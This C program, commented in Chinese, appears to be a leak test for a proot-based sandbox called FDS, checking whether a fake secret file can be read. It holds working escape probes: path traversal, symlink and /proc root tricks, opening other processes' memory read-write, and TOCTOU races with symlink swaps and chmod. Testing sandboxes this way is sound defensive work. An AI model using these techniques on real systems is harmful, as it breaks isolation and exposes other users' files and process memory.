// 在环境里跑：想尽办法读 FDS 自己文件夹里的一个假秘密。读到就是漏了。
#define _GNU_SOURCE
#include <dirent.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <unistd.h>
static int look(const char *how, int fd) { char b[64] = {0}; if (fd < 0) return 0; int n = read(fd, b, 63); close(fd); if (n > 0 && strstr(b, "FDS-SECRET")) { printf("LEAK %s\n", how); return 1; } return 0; }
static char A[600], B[600]; static volatile int stop; static char shared[700];
static void *swap(void *x) { (void)x; while (!stop) { rename("/tmp/l1", "/tmp/r"); symlink(A, "/tmp/l1"); rename("/tmp/l2", "/tmp/r"); symlink("/etc/alpine-release", "/tmp/l2"); char t[700]; (void)t; } return 0; }
static void *text(void *x) { (void)x; while (!stop) { memcpy(shared, A, strlen(A) + 1); memcpy(shared, "/etc/alpine-release", 20); } return 0; }
static void *flip(void *x) { (void)x; while (!stop) { int f = open("/tmp/c1", O_CREAT | O_WRONLY, 0600); close(f); rename("/tmp/c1", "/tmp/c"); symlink(A, "/tmp/c2"); rename("/tmp/c2", "/tmp/c"); } return 0; }
// 系统记的真实身份。环境里看到的 0 是装出来的
static int who(const char *pid) { char p[64], b[2048] = {0}; snprintf(p, sizeof p, "/proc/%s/status", pid); int f = open(p, O_RDONLY); if (f < 0) return -1; if (read(f, b, 2047) < 0) b[0] = 0; close(f); char *u = strstr(b, "\nUid:"); return u ? atoi(u + 5) : -1; }
int main(int n, char **v) {
  int me = who("self"); printf("my real uid %d\n", me);
  const char *s = v[1]; char p[900]; int bad = 0; strcpy(A, s);
  bad |= look("plain path", open(s, O_RDONLY)); snprintf(p, sizeof p, "/../../../../../../../..%s", s); bad |= look("dotdot", open(p, O_RDONLY));
  unlink("/tmp/x"); symlink(s, "/tmp/x"); bad |= look("symlink", open("/tmp/x", O_RDONLY));
  snprintf(p, sizeof p, "/proc/self/root%s", s); bad |= look("/proc/self/root", open(p, O_RDONLY));
  snprintf(p, sizeof p, "/proc/thread-self/root%s", s); bad |= look("/proc/thread-self/root", open(p, O_RDONLY));
  int d = open("/", O_RDONLY | O_DIRECTORY); snprintf(p, sizeof p, "../../../../../../..%s", s); bad |= look("dirfd", openat(d, p, O_RDONLY));
  int d2 = open("/proc/self/root", O_RDONLY | O_DIRECTORY); bad |= look("root dirfd", openat(d2, s + 1, O_RDONLY));
  DIR *q = opendir("/proc"); struct dirent *e; int seen = 0;
  while ((e = readdir(q))) { int pid = atoi(e->d_name); if (pid <= 0) continue; seen++; char c[64] = {0}; snprintf(p, sizeof p, "/proc/%d/cmdline", pid); int f = open(p, O_RDONLY); if (f >= 0) { if (read(f, c, 63) < 0) c[0] = 0; close(f); }
    for (int k = 0; k < 2; k++) { snprintf(p, sizeof p, "/proc/%d/%s%s", pid, k ? "cwd" : "root", s); char w[80]; snprintf(w, sizeof w, "/proc/pid/%s of %s", k ? "cwd" : "root", c); bad |= look(w, open(p, O_RDONLY)); }
    if (strstr(c, "app.fds") || strstr(c, "proot")) { snprintf(p, sizeof p, "/proc/%d/mem", pid); int m = open(p, O_RDWR); int u = who(e->d_name); if (m >= 0) { if (u != me) { printf("LEAK memory of %s, uid %d\n", c, u); bad = 1; } close(m); } snprintf(p, sizeof p, "/proc/%d/fd", pid); DIR *y = opendir(p); int files = 0; if (y) { while (readdir(y)) files++; closedir(y); } printf("sees process %s, uid %d, its open files: %d\n", c, u, files); } }
  printf("processes seen: %d\n", seen);
  pthread_t a, b; pthread_create(&a, 0, swap, 0); int hits = 0, tries = 0; for (int i = 0; i < 20000 && !hits; i++) { tries++; hits |= look("race: swapping a link", open(i & 1 ? "/tmp/l1" : "/tmp/r", O_RDONLY)); } stop = 1; pthread_join(a, 0); printf("link race: %d tries\n", tries); bad |= hits;
  stop = 0; hits = 0; tries = 0; pthread_create(&b, 0, text, 0); for (int i = 0; i < 40000 && !hits; i++) { tries++; hits |= look("race: changing the path text", open(shared, O_RDONLY)); } stop = 1; pthread_join(b, 0); printf("text race: %d tries\n", tries); bad |= hits;
  // 改权限时把文件换成指向外面的链接
  stop = 0; pthread_t c; pthread_create(&c, 0, flip, 0); for (int i = 0; i < 20000; i++) chmod("/tmp/c", 0777); stop = 1; pthread_join(c, 0);
  // 直接改 FDS 的设置文件
  int w = open(s, O_WRONLY | O_APPEND); if (w >= 0) { printf("LEAK can write\n"); bad = 1; }
  puts(bad ? "RESULT leaked" : "RESULT held"); return bad;
}
